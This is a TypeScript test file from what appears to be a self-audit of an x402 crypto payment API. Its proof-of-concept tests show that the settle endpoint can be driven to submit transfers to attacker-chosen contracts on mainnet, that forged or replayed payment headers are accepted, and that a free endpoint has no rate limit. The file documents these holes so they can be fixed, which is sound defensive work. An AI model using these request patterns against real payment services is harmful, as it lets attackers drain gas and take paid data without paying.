// Self-audit 2026-12 (api-auth) — x402 seller/facilitator PoCs. No network, no chain: the on-chain writer is a
// spy injected into the REAL DirectFacilitator + directSettler, and the routes are the real route modules.
//
// API-AUTH-01: POST /api/x402/settle accepts caller-chosen paymentRequirements, so the server's root signer is
//              made to submit `transferWithAuthorization` to an ATTACKER-CHOSEN contract, on Base MAINNET (8453),
//              even though the deployment only advertises base-sepolia.
// API-AUTH-02: GET /api/x402/score serves the paid resource on a signature-only check — a self-signed
//              authorization from an EMPTY wallet is accepted, the same header can be replayed, and every request
//              makes the server's gas payer submit a transfer that can only revert on-chain.
// API-AUTH-05: the free twin /api/attribution/score-v2 computes the same paid score with no auth and no limit.
import { beforeEach, describe, expect, it, vi } from 'vitest'
import { generatePrivateKey, privateKeyToAccount } from 'viem/accounts'
import { EIP3009_TRANSFER_TYPES, usdcDomainFor } from '@/lib/x402/verifyAuthorization'
import { encodePaymentPayload } from '@/lib/x402/protocol'

const h = vi.hoisted(() => ({
  submit: vi.fn(async () => ({ txHash: ('0x' + '11'.repeat(32)) as `0x${string}`, status: 'reverted' as const })),
  score: vi.fn(async () => ({ score: 1, source: 'mock' })),
  resolve: vi.fn(async () => ({ activity: {}, source: 'mock', degraded: null })),
}))

vi.mock('@/lib/x402/settleLog', () => ({ logSettleEvent: () => {} }))
vi.mock('@/lib/attribution/serverScore', () => ({ getServerLegacyScore: h.score }))
vi.mock('@/lib/attribution/provider', () => ({ resolveWalletActivity: h.resolve }))
vi.mock('@/lib/attribution/score', () => ({ computeScore: () => ({ score: 1, tier: 'bronze' }) }))
vi.mock('@/lib/attribution/providers/referrals', () => ({ buildReferralFetcher: () => undefined }))
vi.mock('@/lib/attribution/providers/chainalysis', () => ({ buildSanctionsFetcher: () => undefined }))
vi.mock('@/lib/attribution/providers/nansen', () => ({ buildNansenRiskFetcher: () => undefined }))
vi.mock('@/lib/web2/supabase', () => ({ getServiceClient: () => ({}) }))
vi.mock('@/lib/x402/config', async (orig) => {
  const actual = await orig<typeof import('@/lib/x402/config')>()
  const { DirectFacilitator } = await import('@/lib/x402/directFacilitator')
  const { directSettler } = await import('@/lib/x402/directSettler')
  return {
    ...actual,
    // Exactly what production builds for X402_SETTLE_PROVIDER=direct, except the chain writer is a spy.
    getFacilitator: () => new DirectFacilitator({ supportedNetworks: actual.supportedNetworks(), settler: directSettler({ writer: { submit: h.submit } }) }),
  }
})

const PAY_TO = '0x000000000000000000000000000000000000beef'

async function signAuth(network: string, asset: string, to: string, value: string) {
  const acct = privateKeyToAccount(generatePrivateKey()) // fresh key: holds no USDC, no ETH
  const now = Math.floor(Date.now() / 1000)
  const authorization = { from: acct.address, to, value, validAfter: String(now - 10), validBefore: String(now + 600), nonce: ('0x' + '22'.repeat(32)) }
  const signature = await acct.signTypedData({
    domain: usdcDomainFor(network, asset)!, types: EIP3009_TRANSFER_TYPES, primaryType: 'TransferWithAuthorization',
    message: { ...authorization, from: acct.address, to: to as `0x${string}`, value: BigInt(value), validAfter: BigInt(authorization.validAfter), validBefore: BigInt(authorization.validBefore), nonce: authorization.nonce as `0x${string}` },
  })
  return { acct, payload: { x402Version: 2, scheme: 'exact' as const, network, payload: { signature, authorization } } }
}

beforeEach(() => {
  h.submit.mockClear(); h.score.mockClear(); h.resolve.mockClear()
  process.env.X402_SETTLE_PROVIDER = 'direct'
  process.env.X402_SUPPORTED_NETWORKS = 'base-sepolia'
  process.env.X402_PAY_TO = PAY_TO
})

describe('API-AUTH-01 unauthenticated /api/x402/settle drives the root gas payer at attacker-chosen targets', () => {
  it('submits on Base mainnet to an arbitrary contract, although only base-sepolia is configured', async () => {
    const { POST } = await import('@/app/api/x402/settle/route')
    const attackerContract = '0x00000000000000000000000000000000DeaDBeef'
    const attackerPayTo = '0x000000000000000000000000000000000000a77a'
    const { payload } = await signAuth('base', attackerContract, attackerPayTo, '1')
    const paymentRequirements = {
      scheme: 'exact', network: 'base', maxAmountRequired: '1', asset: attackerContract, payTo: attackerPayTo,
      resource: 'x', nonce: 'x', validUntil: Math.floor(Date.now() / 1000) + 600,
    }
    const res = await POST(new Request('http://localhost/api/x402/settle', {
      method: 'POST', headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ paymentRequirements, paymentPayload: payload }),
    }) as never)
    expect(res.status).toBe(200)
    expect(h.submit).toHaveBeenCalledTimes(1)
    const call = (h.submit.mock.calls[0] as unknown as [{ chainId: number; usdc: string; to: string }])[0]
    expect(call.chainId).toBe(8453) // Base MAINNET, outside X402_SUPPORTED_NETWORKS
    expect(call.usdc.toLowerCase()).toBe(attackerContract.toLowerCase()) // arbitrary call target
    expect(call.to.toLowerCase()).toBe(attackerPayTo.toLowerCase())
  })
})

describe('API-AUTH-02 /api/x402/score serves without funds and replays one payment', () => {
  it('an empty wallet\'s self-signed header is accepted twice; each call queues a doomed gas-paid transfer', async () => {
    const { GET } = await import('@/app/api/x402/score/route')
    const usdc = '0x036CbD53842c5426634e7929541eC2318f3dCF7e'
    const { payload } = await signAuth('base-sepolia', usdc, PAY_TO, '10000')
    const header = encodePaymentPayload(payload)
    const call = () => GET(new Request('http://localhost/api/x402/score?address=0x1111111111111111111111111111111111111111', {
      headers: { 'payment-signature': header },
    }) as never)
    const first = await (await call()).json()
    const second = await (await call()).json()
    expect(first.paid).toBe(true)
    expect(second.paid).toBe(true) // same authorization, served again
    expect(h.score).toHaveBeenCalledTimes(2)
    await new Promise((r) => setTimeout(r, 10)) // settle is fire-and-forget
    expect(h.submit).toHaveBeenCalledTimes(2) // two submissions; on-chain both revert (no balance / nonce used)
  })
})

describe('API-AUTH-05 /api/attribution/score-v2 is the same compute, free and unthrottled', () => {
  it('serves 60 back-to-back requests with no payment, auth or 429', async () => {
    const { GET } = await import('@/app/api/(web2)/attribution/score-v2/route')
    let ok = 0
    for (let i = 0; i < 60; i++) {
      const res = await GET(new Request('http://localhost/api/attribution/score-v2?address=0x1111111111111111111111111111111111111111&legacy=0') as never)
      if (res.status === 200) ok++
    }
    expect(ok).toBe(60)
    expect(h.resolve).toHaveBeenCalledTimes(60) // every call fans out to the keyed provider layer
  })
})
